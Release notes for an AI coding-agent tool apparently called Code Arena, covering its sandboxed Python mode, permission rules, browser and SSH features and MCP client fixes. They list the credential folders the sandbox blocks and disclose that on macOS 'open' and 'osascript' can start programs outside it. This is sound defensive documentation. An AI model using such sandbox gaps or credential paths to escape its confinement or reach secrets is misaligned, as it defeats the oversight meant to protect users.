Safe Python by default, browser tools over DevTools, SSH hosts with a remote window, the MCP 2025-11-25 client, collapsible tool calls with a Commands list, a plan and checklist that follow the work, a mode change that takes effect at once, turn times and answer votes, and goals worked on until they are met.

### :boom: Breaking changes & Deprecations

- **`run_code` runs safe unless a call says `safe: false`.** A program that wrote the project, reached the
  network or called tools through `import arena` now needs a full run, which asks first; `tools.codeSafe: false`
  makes full runs the default again. Its subject, which the question shows and kept rules match, begins with
  `[safe] ` or `[full] `; a rule's pattern is matched against the program alone and against what follows the mark
  too, so `run_code(import os*)` and `run_code((fresh)*)` still hold. A pattern that begins with a mark
  (`run_code([safe] *)`) is matched against the subject whole, so an allow rule for safe runs never passes a full
  run whose program begins `[safe] `; one that is only a mark's start (`run_code([f*)`) is the program's, and
  passes no program that begins with a mark itself. PreToolUse hooks see `safe` in `tool_input` as the call runs (the person's
  default put in), as they see every tool's defaults now. Safe and full runs each have their own
  interpreter. Every run's interpreter is now the leader of its own process group, stopped whole on its time
  limit, Stop and the session's end.
- **`agent.maxSteps` is gone.** A turn no longer stops after a number of requests to the model: it runs until
  the model gives its answer or the person stops it (Stop, Ctrl+C). An `agent.maxSteps` left in a settings file
  is no setting any more: it stays in the file, is listed apart with the other keys Code Arena does not know,
  and changes nothing.
- **Goals are worked on until they are met unless a limit is set.** A goal set with `/goal`, `--goal`, the
  IDE or the native window's form has no budget by default. A limit applies only when the person gives it
  (`--steps`, `--minutes`, `--tokens`, or the form's fields with "Until it is met" unticked), and only the
  limits given count. Such a goal reaches Arena with no budget, as does one with fewer than all three limits:
  Arena keeps all three or none, and would refuse a limit sent empty.
- **Unattended work is unbounded.** A `-p` run, a loop's run and a sub-agent (the goal's condition check
  among them) now run until the model ends or they are stopped, so unattended work can spend without limit.
  A goal's `--steps` bound the session's own turns only (`-p --goal "… --steps N"` ends a turn that runs on
  at its steps left): the sub-agents those turns start and the goal's condition check are not counted in them
  and have no bound. A loop's run takes no goal: `/loop stop N` ends it. Each of these ends when the model ends
  it, or by a signal to the run, `/loop stop`, or the sub-agent's Stop in Tasks. A goal's `--minutes` and
  `--tokens` are checked between turns only: they end the goal after a turn, not a turn that never ends. A
  `-p` run without `--goal` that takes up a session whose goal is still worked on does not work on that goal
  and is not held to its steps.

### :sparkles: New features & Enhancements

- **Tool calls and commands no longer crowd the chat.** Under each step's words its calls are one line, closed
  by default, in the words both faces use: "Ran 3 commands, read 4 files, edited cart.rs · 1 failed", or one
  call's own "Ran cargo test · exit 1 · 12.4s". The call that runs is said live in it ("Running cargo test ·
  12s"), and steps of calls only that follow it join it, so a run of them is one line. Calls that failed or were
  not allowed stay pinned under the line as their one-line heads; each file an edit changed is a chip ("cart.rs
  +4 −1") that opens the compare, and the full diff shows when the line is opened. A click, Enter or Space opens
  the line to the calls' cards, and what was opened stays so when the step is drawn again. The new setting
  `codeArena.chat.toolCalls` chooses `collapsed` (the default), `expanded` (every line open) or `hidden` (none
  drawn but the failures and a sub-agent that failed, was not allowed or waits; a line under the turn, "12 tool
  calls · Show"); a call that waits for you, and its question, are always shown. A turn's lines are the same as
  it streams and read back after a restart, and a turn stopped in a step of calls only keeps its "N files
  changed" and its rating under it. **Expand Tool Calls** and **Collapse Tool Calls** in the palette open or close
  them all until the setting changes.
- **A Commands list** at the top of the Tasks view: the commands the agent ran in the thread, with the session's
  jobs, those that run first, then the newest. Each says where it stands with an icon and in words, its command
  and "exit code 1 · 12.4s"; it opens to its output and has **Show in chat**, which goes to its step and opens its
  line. It is reached from the terminal icon on a line of calls or a command's card, from the chat header's Tasks
  button and from **Show Commands** in the palette; its links and the terminal icons are reached by the keys too.
  The browser page has the same lines, pinned failures and live line, a **Commands · N, M running** list over the
  box whose jobs open to their output and say a stopped job stopped, and follows `codeArena.chat.toolCalls`.
- A failed command read back after Code Arena started again stays failed, with its exit code: it is read from
  the head of its stored result when the run that made it is gone.
- **Context7 as a preset MCP server.** The setting `mcp.context7` (off by default; also a Turn On button in the
  MCP servers dialog) adds Context7 (https://mcp.context7.com/mcp), as Context7's docs give it for HTTP clients,
  from the next new session: the model looks up a library's, framework's or API's current docs and code examples,
  and is told to.
  Its `resolve-library-id` and `query-docs` run without asking whatever the server says of them; any other tool it
  lists asks as a command does. Its key is optional: `CONTEXT7_API_KEY`, else the keyring's secret of service
  `code-arena-mcp`, server `context7` (on Linux, `secret-tool store --label "Code Arena: Context7" service
  code-arena-mcp server context7`, the key typed at its prompt); with none, no `Authorization` is sent and Context7
  answers at its lower anonymous rate. A person's own `mcpServers.context7` is used instead of the preset.
- **MCP: the protocol version is agreed, and the client keeps up with what a server says.** Code Arena asks for
  2025-11-25 and takes 2025-06-18, 2025-03-26 or 2024-11-05 when the server answers with one; one that answers
  with another, or speaks only newer ones (a stateless 2026-07-28 server), is refused with both lists named and
  is not tried again by itself. The version agreed is shown in the MCP servers dialog and `/mcp`, and sent as
  `MCP-Protocol-Version` on HTTP. A server's own requests are answered (`ping` empty, any other "method not
  found"), on stdio and on an HTTP stream alike. An HTTP server's session is kept, begun again once (and the
  request sent again) when the server ends it, and ended (DELETE) when the IDE quits or a chat or `-p` run ends.
  A stream closed before its answer is resumed from its last event. A server that says its tools changed is listed again: the tools it adds
  join from the next request (after what the model was sent, which is never rewritten), and the model is told
  what was added, taken away or changed. A server's progress reports are shown on the running call (ten a second
  at most, the last always). Stopping a call tells the server (`notifications/cancelled`). A result's
  `structuredContent` and `resource_link` items reach the model as text it can use.

- **How long an answer took, where it is shown.** While a turn runs, the native window's line under the thread
  ("Working… 12 s", "Waiting for the model… 12 s"), its status bar and the web page count its time from when it
  began, a window opened mid-turn too (`turn_start{at}`, `state.turn_started_at`, each with the session's clock
  `now` when said again, so a face on a machine whose clock is off counts on its own). Its end says the whole time in
  the answer's footer, and in the footer's tooltip how it went: the model's part, the calls' (those that ran at
  once counted once) and the time it waited for your answer to the turn's own questions (a background
  sub-agent's question is not), which is not counted as work. A stopped or failed turn shows its time as well (on
  its "Stopped after 3 s." line when the model said nothing), a turn that ended in a step of calls only keeps its
  footer, and the time is kept with the session, so a thread read again shows the same, on the web page too. A
  turn a hook blocked keeps nothing, so the answer before keeps its own. The web page has the same footer under an
  answer, and the terminal says the time with the tokens at a turn's end (and after a stop or a failure); its turns
  and `run`'s keep their whole time, which the IDE's footer says alone.
- **Thumbs on every answer.** An answer can be rated up or down in every session, kept here only or not: in the
  native window, on the web page, and with `/rate up|down [REASON] [words]` (`/rate clear` takes it back) in the
  terminal and the IDE's box. The rating is kept with the session whole (the side, the reason, the words, whether
  the chat is shared) and comes back with the thread. Arena is told it by the sync once the chat is kept there:
  a rating given while it was kept here only, while sync was off or while Arena was out of reach is sent then,
  each change once (one taken back is taken back there), and one changed while it was on its way is sent again.
  One Arena refuses for now (the account not allowed, a conflict, too many requests, its own error) is tried a few
  times over a quarter of a minute, the others sent meanwhile and closing not held for it, then said and left until
  it changes; one it will never take (400, 404, 422) is said and left. A chat deleted in Arena takes its ratings with
  it: the next chat `/sync on` makes is sent them again. A fork shows the ratings it took, but they are the session's
  it came from, which sends each to Arena once: the fork sends only those it changes, and none it took shares the
  chat. The running turn has no answer to rate yet. A job's end and a goal's next turn are part of the answer before
  them, which holds one rating; a goal's run is an answer of its own. The chat is offered to the admins only when it
  is kept in Arena. The Sessions view counts each session's answers rated up and down.
- **`BUILDER_SANDBOX=1 scripts/in-builder.sh` runs run_code's safe-mode tests, and fails where they cannot run.**
  Only then does it lift Docker's seccomp and AppArmor profiles and its masked /proc, so that bubblewrap can make
  its sandbox, and set `SAFE_TESTS_REQUIRED=1`; the builder image needs bubblewrap and python3 for it
  (`docker build -t code-arena-builder docker/builder`). By default every build stays confined and those tests say
  they skipped. Linux CI requires them: it lifts Ubuntu's AppArmor restriction on unprivileged user namespaces, and
  fails where bubblewrap still cannot make the safe sandbox.
- **A browser of Code Arena's own for the web app being built.** When a Chrome, Chromium, Edge or Brave is
  installed, the agent has 21 `browser_*` tools over the DevTools protocol, listed for the model rather than sent
  whole with every request (some 11 KB): it loads those it wants with `load_tools`, which names every tool listed so
  they are known after a compaction too, or by calling one. They open (a dev server a command printed, without its
  address), navigate, an accessibility snapshot with uids, screenshots into
  `.code-arena/media`, click, fill, type, press, hover, wait for a text, run JavaScript, the console, the
  requests and their bodies, emulation (viewport, colour scheme, user agent, network and CPU throttling,
  geolocation), a performance trace said short (LCP, CLS, long tasks, the largest requests), dialogs and
  pages. It is never the person's own Chrome: a profile of its own for each folder under the data folder,
  signed out, headless, no sync, extensions or reports home. Looking is a reading tool (plan mode too);
  acting asks as a command does, its subject the page's address, so `browser_*(http://localhost:*)` lets it
  act on this machine. The IDE's **Browser** view (in the panel, dockable) shows the page as it changes and
  sends the person's clicks, keys and addresses to it; a picture is sent only once the last was drawn, and
  decoded off the window's thread. Settings: `browser.enabled`, `browser.executable` (also the browser the
  IDE opens its page in, and the diagrams' Chrome), `browser.headless`, `browser.args`; turned off, a running
  browser closes at once and the tools refuse. A call runs on the page it was asked about, at the address it was
  asked about (put in by Code Arena, never by the model), or is refused. "Always" spares a browser tool's questions on
  one site (scheme, host and port), and is not offered for a file or a call with no page. A file is opened and read
  only inside the workspace's folders, and once a page loaded a file outside them (a frame, a script, a picture, a
  style sheet) nothing of the browser is read until it is closed. On Linux
  and macOS the DevTools are a pipe only Code Arena holds (no port a sandboxed command could reach); on Windows a port
  Chrome chooses. Downloads are refused, and the page's own address is said without its secrets. The page tools take
  a `page` number; `back` and `forward` stay within the site asked about; an action that opens a dialog says so at
  once. `browser_request` and `browser_network` hide what
  is named as a sign-in: cookies, authorization and headers named as a key, a token or auth, an address's secret
  query values and OAuth `code`, all a sent form's or JSON body's password, token and key fields hold, and an
  answer's JSON fields named as a password, token or secret (a body with nothing hidden is shown as it came). A
  page's console lines, addresses and bodies sent are kept to 16 KB each. A browser call's address is kept with it,
  so a reloaded or resumed thread shows it. The browser ends with Code Arena however it ends (on Linux; a terminal
  closed on the chat or a normal exit, elsewhere, on Windows with `taskkill /T`), and one an earlier run left on
  the folder's profile is ended before another starts. A trace is written as it is read and
  said from its file, at most 256 MB. On the GPU renderer the view draws each picture into one place of the
  atlas, written over, so pictures neither push the text's glyphs out every few frames nor stop being drawn.
  One list of where browsers are installed now serves the agent's browser, the IDE's app window and the
  diagrams. See `docs/browser.md`.
- `CODE_ARENA_USAGE_LOG=<path>` appends one JSON line per request the model answered: its time, model and purpose
  (`main`, `summary` or `side`), its bytes (and those of the system prompt and the tools), the prompt, cached,
  completion and thinking tokens as the provider counted them (`null` where it said none), and how it finished.
  It never holds what was said or a key. A usage that gives its cached tokens as `prompt_cache_hit_tokens` (as
  DeepSeek's is said to) is read too.
- A provider of one's own on DashScope (its regional hosts, Model Studio's `*.maas.aliyuncs.com` and QwenCloud's
  MaaS hosts) is asked with DashScope's cache header and its `cache_control` marks on the last part of the system
  message and, in a streamed request, of the last message, as qwen-code sets them (but an empty text, left
  unmarked). `api.openai.com` is asked with a `prompt_cache_key` made from the session (sub-agents' requests carry
  their session's). A provider's `"cache": "dashscope" | "openai-key" | "none"` in `credentials.json` says which
  for any address; another word leaves the provider out until it is logged in to again, which drops the word.
  Neither has been tried against the real provider yet.
- **`run_code` has a safe mode, and it is the default** (`tools.codeSafe`). A safe run reaches no network,
  writes only in the session's scratch folder (on disk in Code Arena's data folder, at most 1 GiB with what its
  processes hold open of deleted files: watched while its interpreter lives, between calls too, and an interpreter
  that grows it past that is stopped and the folder emptied; a folder a killed session left is removed at the next
  session's first safe run) and its own shared memory (a tmpfs of at most 256 MiB on Linux), reads the project read-only and the interpreter's own files but none of the
  person's secrets (`~/.ssh`, `~/.gnupg`, `~/.aws`, `~/.config`, `~/.cache`, `~/.qwen`, keyrings, browsers' profiles, Code
  Arena's own folders and more), gets no variable that looks like a key, has no `import arena`, and is held to
  1 GiB of address space and 120 s of CPU for each process, files of 100 MiB, 64 processes and 256 open files
  (`tools.codeMemoryMb` and the others only lower them, a project's settings never raise them, and the tool's
  description names those in force). What the project's virtual environment names (`pyvenv.cfg`'s `home`, its
  `python`'s link) is read only where it is a real Python installation away from the secrets. Its plots are
  copied into `.code-arena/plots`, as a full run's are kept: only regular files that are PNGs in its scratch
  folder, never a pipe it names (which is not waited on) nor a file reached through a link, each file once, at
  most 20 of them and 100 MiB a run, 500 MiB a session, and never written through a `.code-arena` or `plots` that is a link. What
  a run prints on one line is read in pieces of 1 MiB, so a line that never ends costs Code Arena no more memory
  than that. On its time limit,
  Stop and the session's end it is stopped with all it started. On Linux it runs in bubblewrap (0.8 or newer),
  where its programs make no user namespace of their own, a Unix socket in a folder it reads is covered when its
  interpreter starts, and a process that hides what it holds open (undumpable) stops the interpreter; there it
  is contained, so **Always** is offered for it, auto-edit mode runs it without asking and plan mode runs it;
  where bubblewrap is missing a safe run is refused, with how to install it, before the person is asked (the
  next safe run looks again, so installing it needs no restart). Where a
  kept rule denies reading or listing files (`read_file(.env*)`, `grep`, `glob`, `list_dir`, the code tools) or
  any command of `run_shell` or `git`, a safe run asks instead, since it reads the whole project. A call read back after a start is marked `[safe]` or
  `[full]` as it ran, refused or denied calls too.
  On macOS it runs in `sandbox-exec`, whose profile has not been tried against attacks (`open` and `osascript`
  can start programs outside it), and on Windows it is only held to a Job Object's limits, not isolated: there it
  asks as a full run does. The model asks for a full run with `safe: false`, which asks as before.
  docs/run-code-safe-mode.md says what it guards on each system and what it does not.
- **SSH hosts in the native window.** Connect to Host… (the palette, the File menu, the status bar's remote
  item and the empty editor's welcome) lists the hosts of `~/.ssh/config` and those connected to before, or
  takes `user@host[:port]`; a host's folder is picked over the link and opens in a window of its own, with the
  session running on the host (`code-arena ide --ssh HOST -C FOLDER` does the same from a terminal). It is the
  system's own ssh with your agent and keys, never asked for a password (`BatchMode`); a host that needs one
  says how to set up a key. The window shows the host in its title, the command center and the status bar.
  `--mode`, `--model`, `--thinking`, `--add-dir`, `-c`, `--fork-session` and `--plan` with `--ssh` go to the
  host's session.
  - The window and the host's driver (`code-arena ide --stdio`, its standard output the protocol's alone) say
    a hello with their version and protocol, and refuse each other with words that name both when they differ.
  - A Linux host without this version is offered, on your yes, this computer's static build (the release's
    `code-arena-VERSION-linux-x64-static.tar.gz` or `-arm64-static`, put in the data folder's `remote/` with
    its `SHA256SUMS`), uploaded over the link to `~/.code-arena/bin` and checked there by its SHA-256. Nothing
    is downloaded on the host. A macOS or other host is told what to install.
  - The host uses its own Code Arena login; Sign In to Arena on the host signs in there. `remote.sendKey` lists
    the hosts this computer's Arena key may be sent to, inside the hello over the link only (never in a command
    line, the environment or a log), kept in the host's memory for that run.
  - A link that drops is said in a banner and connected again by itself, the stored session resumed in the mode,
    model and thinking the window showed; the chat's box keeps its message until the link is up, and the window
    starts its language servers and asks for its terminals again. A host down, or a link gone, is tried again
    by itself, later each time; a key or a host key refused, ssh missing here, or no Code Arena of this version
    there waits for Reconnect, so no sign-in is tried again unattended (a host's lockout counts each one).
  - One driver runs a session: a driver whose link dropped unheard (a network gone, a computer asleep), or
    whose window is another's, is stopped by the one that takes the session up (`--resume`, `-c`, a session
    opened in the window) before it reads it, or that one says why not and waits. The window whose session was
    taken up says so and waits for Reconnect instead of taking it back by itself, so two windows on one session
    no longer stop each other in turn. A session another driver runs all the same is said in the thread. A
    driver keeps the session until it has ended, even when its output to the link failed first.
  - While the link is down a save says it was not saved, a message goes back into the chat's box, and Exit says
    the changes cannot be saved instead of closing with them. A link that dies unheard is noticed within 15 s;
    a message sent on it before the host said it took it goes back into the box, hot exit's texts are said
    again on the next link, and a window that leaves while its host does not answer keeps them on this computer
    for the next window on that folder.
  - What would have acted on the host's desktop is done here: an attached file is sent as its bytes, a picture
    or a sound opens from a copy fetched here (a folder says why it cannot) into a folder only you may read, a
    link to the host's localhost (a dev server's, with or without a port) opens through an `ssh -L` forward
    once the host says it runs (so a port here another program took first is never opened for it: another is
    tried; never through a `ControlMaster` connection of yours, so it closes with the window; a second click while
    it opens uses the same), and the Ports view says the folder is on the host. The copies fetched are taken
    away when the window closes. A second `--ssh` launch on the same host and folder
    raises the window open on it, whatever window holds the desktop's guard; a window opened on the host's
    home is found by `~` too.
  - The host is not trusted with this computer's files: a file is sent only when you dropped, pasted or picked
    it here (a pick's answer is taken once), never larger than the attach limit, and a message the host says
    that only this computer's side may say is passed over, its kind read from the whole line as the window reads
    it (anywhere in the line, spaced, escaped or said twice). A key a window forwarded is never written on the
    host, and signing in or out there puts it away for the run (a sign-out does not revoke it, and leaves the
    host's own login as it was).
  - `CODE_ARENA_SSH` names another ssh program, and `CODE_ARENA_REMOTE_BUILDS` a folder of builds looked in
    first.
- A model that makes the same calls with the same results four steps in a row is told once to try another
  way or say what blocks it. The turn goes on: this is a note, not a limit.
- A goal's check after a turn can be stopped. In the terminal Ctrl+C stops it as it stops a turn: the turn is
  counted and the goal paused, and the commands with no time limit it started stop. In the IDE the check is
  the turn's last part, after the turn's changes are committed, or proposed with `git.autoCommit.review`
  (`git.autoCommit`), as in the terminal: the faces show the turn running until it ends (`turn_end` comes after
  it), and Stop stops it the same way. The goal bar's **Pause** or **Cancel** ends it, the turn counted and the
  goal left as the person left it; quitting ends it; the check's sub-agent can be stopped in **Tasks** and its
  questions answered; a face that connects meanwhile is shown the thread and what the check said since it
  began, a question its sub-agent waits on among it. What the faces say while the turn's changes are committed
  is read once the commit is made (a Stop then stops the check), so that no commit is cut half made. Before,
  nothing the faces said reached the IDE until the check ended.
- The native window draws a turn a step at a time: each step is the model's words, then the calls it made under
  them, where before all of a turn's calls came above all of its words. A turn of hundreds of steps keeps views
  for its newest steps only while it is followed, as it runs and once read back, and never lets go of the step
  being written or of a question or call that waits for the person; **Show earlier (N more steps)**, or reading
  back up to the top, draws the earlier ones again. The turn's own parts (its footer and Copy, its rating, the
  files it changed) stay under its last step, and Copy All gives its steps as one answer. A long turn that
  summarizes its own earlier steps shows the **Chat compacted** mark between the two steps it falls between, live
  as when the session is read back.
- `read_file` gives as many whole lines as fit in one result (16,000 characters), from its offset or from line 1,
  then `… lines A-B of T shown; read on with offset B+1.`; `read_result` does the same with `from`, cuts a line
  past 2,000 characters as `read_file` does, and gives what `find` finds within the same size, then how many more
  lines hold it and the `from` to look on with. Before, a range past that size reached the model as its first 80
  and last 40 lines with a gap between, and a big file read without a range as its first 30 lines. A range that
  fits is given as before, and a program that `run_code` runs still reads all of a range it asks for. A
  `PostToolUse` hook's words follow a result and no longer count toward its size, so they never turn a read that
  fits into its start and its end. They reach the model whole within what the result leaves of its size (a type
  check's 20 errors after an edit are read whole, as before), or within 4,000 characters after a result that
  fills it; past that the model reads their start, their end and the lines between that look like errors, and
  `read_result` reads them by the handle named after them (all of them up to 524,288 characters, else their start
  and their end). A sub-agent, which keeps nothing aside, reads them cut at the result's size.
- The system prompt goes from what changes least to what changes most: who Code Arena is and how it works, the
  instructions files, the skills' list, what it remembers, then `<environment>` (system, folder, branch, date,
  mode) last. A new day or another branch now leaves all before it as the model's engine cached it; before, the
  environment came before the skills and the memory, and a change there made them new too.
- The `task` tool's list of sub-agents is read once when the session's crew is made (each turn), not from disk
  each time the tools are listed, several times a step.
- The plan and the checklist keep up with the work, as qwen-code keeps its todo list. While either has items
  open, the model is reminded of them (a short line of the open items, at most six of each, then "+N more")
  after the tool results of every third step and at the start of a turn the session begins by itself (a goal's
  next turn, a plan's review, a job's end). The reminder is added after what was sent, never written into it,
  so each request still begins with the one before it; the plan and the checklist are each counted from when
  they were last shown, so ticking the checklist does not hold off the plan's reminder. The system prompt has a
  short Task management part. A turn that ends with steps still doing or to do is sent back once to mark what
  was done or say what is left, never twice, when it did work the plan was not brought up to date for. Work is
  files written or a step's check run; reading, `goal_check`, a tick and a command that is no step's check are
  not, and a refused plan change does not count as bringing it up to date. A turn that did not change the plan
  is sent back only when the plan was changed in this session, a step's check ran, or the files written are an
  open step's: an old plan taken up does not send back every small edit. This is an approximation: a command
  that changes files but is no step's check is not seen as work. The plan tool's result, a refused change's
  too, is the whole plan, a line a step once it is long (at most 8,000 characters, then the open steps that fit,
  the one doing first, and "+N more steps not done"). A step whose check is a command is still done only once
  that command passed.
- A new session in a folder where an earlier session left a plan unfinished offers it, without carrying it on
  by itself: a line with **Carry on with the plan** and **Not now** over the input in the native window and the
  web page, a line naming `/plan resume` in the terminal. A session open in a running process is left out, so a
  second session beside a live one does not copy its plan; Not now, or carrying it on, sets that plan aside for
  the session (it is not offered again after the plan is cleared; `/plan resume` still takes it). The web page
  says whether carrying it on worked, or why not.
- The checklist on in the session shows over the input in the native window and the web page, as the plan
  does (how many items are ticked; a click shows them), and goes with every compaction's summary; the bars are
  told after each `checklist_check` and `run_steps` call.

### :bug: Bugs fixed

- `browser_open` on Windows finds a server on 127.0.0.1 at `localhost`, and opens a bare path (`C:\…`) as a file.
- `browser_press` with `Meta+A` (and copy, cut, paste, undo, redo) acts on macOS.
- A drag in the IDE's Browser view drags on the page (a slider, a selection), and a button let go off the picture is let
  go on the page; on Linux the browser no longer ends with the runtime thread that happened to start it.
- A page a file page opened is judged by the address its opener had when it opened it, and file pages are not read
  from that moment; before, an opener that went to the web at once had its popup read.
- Sessions sharing a folder's browser each judge the files its pages loaded by their own folders; before, the
  first to look decided for all.
- When Chrome does not take the storage file pages share being cleared by its origin, it is cleared by its storage
  key before file pages are refused.
- Once a page loads a file outside the workspace (a script, a picture, a style sheet), nothing of the browser is read
  until it is closed, the document it went to included; a busy page no longer fails a read for its many events.
- A browser that ends as it starts is said at once, not after 30 seconds (a call made as its connection closed waited
  out its deadline).
- A `browser.args` flag that opens the DevTools written with one dash (or `/` on Windows) is left out too, and a code
  review's reviewer is no longer offered the browser's tools that act.
- **Security advisories in two libraries** (GitHub's Dependabot): the zip library is 9 (GHSA-m665-v7pm-7grj critical,
  GHSA-q7v9-x93c-xqv3, GHSA-8hxf-qr8p-62x4), and the IDE's editor takes DOMPurify 3.5.1 (GHSA-hrxw-jjj6-2g2j,
  GHSA-qm7q-q8h9-jg8q). With zip 9, a skill import or a `.vsix` with an entry whose name zip cannot read as text is
  refused whole, with that said, where the entry was taken before.
- A mode chosen while a turn runs is in force from its next call, not from the next prompt: the IDE's mode pill,
  `/mode` typed and agent.mode set from Settings in the IDE, and `/mode` or Shift+Tab (ask, auto-edit, plan) in
  the terminal. The model is told of the change in one short note at its next request; the system prompt stays as
  it was. A question already waiting is decided again: a mode that refuses its call (plan) refuses it at once and
  closes its card in every face with why, while a looser one leaves the card for the person, so a waiting call is
  never run unasked. Sub-agents at work follow a stricter mode at once; a research step's plan, a worker's
  auto-edit and a loop's unattended mode are never loosened by it. The mode stays the session's own, and the
  settings are not written.
- `project_goal`, `project_task` and `checklist_check` change what others see (a project's goals and tasks, a
  chat's checklist) but never asked: they now ask as an MCP tool that writes does, in auto-edit too, and plan mode
  refuses them. `project_plan` still only reads.
- An MCP server's header whose `${VARIABLE}` is not set (or set empty) is no longer sent half filled in (a
  `Bearer ` with no token): it is left out, and the start says which variables are not set.
- An MCP server's JSON-RPC error keeps its code and data for the model, not just its words, and an HTTP refusal's
  body is read (with `Retry-After` when it says to wait). A server whose call ran past its deadline is told the
  call was given up, and a progress report reaches only the call it names.
- An HTTP MCP session that ends while a call's stream is being resumed loses that call's answer and says so; the
  call is not sent again (it may have done its work), and the next one begins a new session.
- An MCP call whose connection breaks, or whose stdio server ends, after the server took it is no longer sent again
  on a new connection: an HTTP stream that breaks is resumed from its last event (one it cut short is read once,
  not again from the resumed stream), and only a call that never reached the server, or a read-only tool's, is sent
  again.
- Persian, CJK and emoji text in an MCP server's streamed answer is no longer cut into U+FFFD where a character
  falls between two network chunks.
- A long MCP call on a server that answers by closing its stream and being polled is no longer given up after 100
  polls: it ends only when the server has said nothing for the call's deadline, and the server is told.
- An MCP call kept waiting only by a stream's keep-alive comments now ends at its deadline.
- A stdio MCP server started through a wrapper (npx, uvx, sh -c) ends with Code Arena's client, with what it
  started (on Windows in a Job Object), also when a closed terminal or a signal ends Code Arena, and a line on its
  stdout that is not UTF-8 no longer ends it.
- A stdio MCP server that no longer reads what is sent to it, or is stuck, is ended at a call's deadline when it
  does not answer a ping either (whose id is the session's next, so a server with 32-bit ids reads it), and started
  again for the next call; the call that stuck it, read-only or not, is not sent again.
- A stdio MCP server that ends as it starts is said to have ended, with its last words, not to have lost a call.
- An MCP tool whose server withdraws its read-only hint asks again before it runs.
- An MCP server's listening stream refused for a while (401, 403, 408, 409, 429) is opened again, one that
  closes at once is not reopened ten times a second, and one that brings nothing for five minutes (its connection
  may have died without a word) is opened again from its last event.

- **A call that was refused, denied or failed reads back so.** A thread read back after a start drew such a call
  (one plan mode or a kept rule refused, a safe run with no sandbox, a tool that failed) as done, with a check:
  only the person's "no" and calls that never ended kept their status. Each call's status is now kept with its
  result when its turn ends, for every tool.
- A goal's step limit now holds from its first turn, and for the person's own messages while it is worked
  on. A turn that reaches it ends well, with its steps counted, and the goal ends on its budget; before, the
  turn failed and the goal was paused as if stopped, its steps not counted, and `-p` exited 1.
- A long turn no longer ends on its second refusal by the window, its ninth answer cut at the output limit
  in all, or a call cut off in the same place as one cut several steps before: each of these now holds only in
  a row.
- Compacting a long turn's own steps keeps the working plan with the summary, and keeps the summary with the
  session, so a session taken up again reads it instead of the whole turn. When the window refuses a request
  in a later turn, the earlier turns are summarized first, so what is kept reads on from a summary of all
  before the turn; the session's kept summary carries the person's message (its first 8,000 characters, not
  its images) and the summary before it, not the plan of that time.
- A turn whose goal the person paused or cancelled while it ran (the goal bar answers at once) is counted on
  that goal, as one whose check is stopped is; before, its steps, tokens and time were left out. A goal
  cancelled while its turn or its check runs says what it spent with that turn; before, its outcome said a
  turn fewer than the goal had.
- A session taken up again after a long turn's steps were summarized, and compacted again (`/compact`) before
  the person says anything more, keeps the summary it starts with whole in the next one, with the steps after
  it; before, that summary was cut at 8,000 characters as if it were the person's message, and what was cut
  (the steps' summary at its end) was lost the next time the session was taken up.
- A goal set in the IDE with a limit that is not a whole number (`"200"`, `1.5`, `-1`) is refused ("The budget
  is out of bounds."); before, the default limit was taken in its place.
- The native window's thread no longer stops following a turn by itself when what it shows gets shorter at its
  end (a call begins, two ended calls fold into one line). It was taken for the person scrolling up, so new steps
  went unseen and the thread was not trimmed at the turn's end.
- A big result the model has used is condensed, or cleared later to make room, under the handle it was kept
  whole by when it came (`r1`), so `read_result` still reads all of it; before, each pass kept what the model
  read of it under a new handle, and the rest could be read only by running the call again. A condensed
  result's lines go by the numbers the whole result has them at (past a view's gap too), lines numbered already
  (`read_file`) are not numbered twice, and the same text kept again keeps its handle.
- A command stopped at its time limit gives what it wrote until then; before, the model was told only that it
  was stopped. A command's output is kept by its first 256 KiB and its last 256 KiB while it runs (before: its
  first 64 MiB, so a longer output lost its end, where errors are), and one past 30,000 characters is kept aside
  whole: `read_result` reads all of it, not only the part cut in the middle. The model's view of a command's
  output past one result (16,000 characters) lists the lines it leaves out that look like errors.
- The native window's thread now stops following a turn only when the person scrolls it up (the wheel or the
  touchpad, the scroll bar). Before, any move up did: showing the Agent's dock group another view (Sessions, the
  plan) and the Agent again, or moving or docking the Agent, left the thread at its top, unfollowed; an Edit box
  taking the keys, or the thread held to a height told late, stopped it too. Built again, the thread now goes back
  to its end and follows on, or, read back, to where it was read, however late what is above it is laid out. A box
  that takes the keys while no turn runs (an Edit box under a long answer) stays seen until the thread grows. Going
  to a quote's answer the thread moves to still keeps the person there; one already in view leaves it following.
- Under a kept read-deny rule in a closed sandbox, "Always" no longer carries over between safe and full runs.
- `run_code`'s Python ends a printed line with a newline alone on Windows too (before: CR LF).
- A safe run whose undumpable processes hand what they hold on from child to child is stopped at the first look.
- A safe run that closes a folder in its scratch folder, however deep, is stopped, and the folder emptied and removed.
- A safe run on Linux can no longer make System V shared memory, message queues or semaphores, which outlived it.
- A safe run no longer reaches a Unix socket a server bound in a folder it reads by a relative name (`tmp/app.sock`).
- On Windows a safe run's folder is named without `\\?\`, so a command it runs through `cmd` works in it.
- A window on an SSH host follows the host's disk again once its link is made again: the open files and the
  Explorer's open folders are watched, and what changed while the link was down is shown.
- A message sent to a host's session while an answer runs, not read yet when the link drops, goes back into the
  chat's box (several: one after the other, after what was typed there meanwhile) instead of being lost; a
  `!command` that ran is never given back.
- A file dropped from this computer on the Explorer of a window on a host says it cannot be copied there, instead
  of the host looking for a file of that path among its own (and copying its own in when it had one).
- A window on a host notices a link that died unheard within 15 s through a `ControlMaster` connection of yours
  too: the host's driver says it is there every 5 s; an earlier build of this version there is refused with words
  and this build offered in its place, and one put right there by hand is taken at the next Reconnect (on a host
  without `cksum` too).
- A window on a host makes a link that was up a while and dropped again at once; a save the drop left unanswered
  says so (and no save answered is said failed), a request made while the link is down says why it was not done,
  and a search left unanswered is asked again.
- Source Control's sync item in a window on a host stops turning, and automatic fetches go on, after a fetch asked
  while the link is down or cut off by a drop.
- Hot exit's texts of a window on a host that closes just as the link drops are kept on this computer for the
  next window on that folder.
- A file of a host's opened here is never copied past its limit, nor waited for after a minute with nothing from
  the host, whatever the host says of it; a copy that fails leaves the one before as it was.
- A fork made before this version no longer sends the ratings it took to its own chat, shared with the admins.
- Two windows started at once after an upgrade both open the store; before, the second failed.
- A rating Arena keeps refusing is tried over a quarter of a minute and left; it holds back neither the others nor the chat.
- A thumb under a job's end or a goal's next turn rates the answer it is part of, which holds one rating only; a
  goal's run is rated apart from the answer before it, whose rating it no longer takes back.
- The web page read again keeps a turn a job's end or a goal began apart, with its own time and rating.
- The rating box offers to share the chat with the admins only while the chat is kept in Arena.
- A turn stopped after it read a message sent meanwhile keeps its time under its last answer, as read again.
- The native window: steps of calls only after a step that only started sub-agents are their own line again;
  before, their calls (failed ones too) were drawn nowhere.
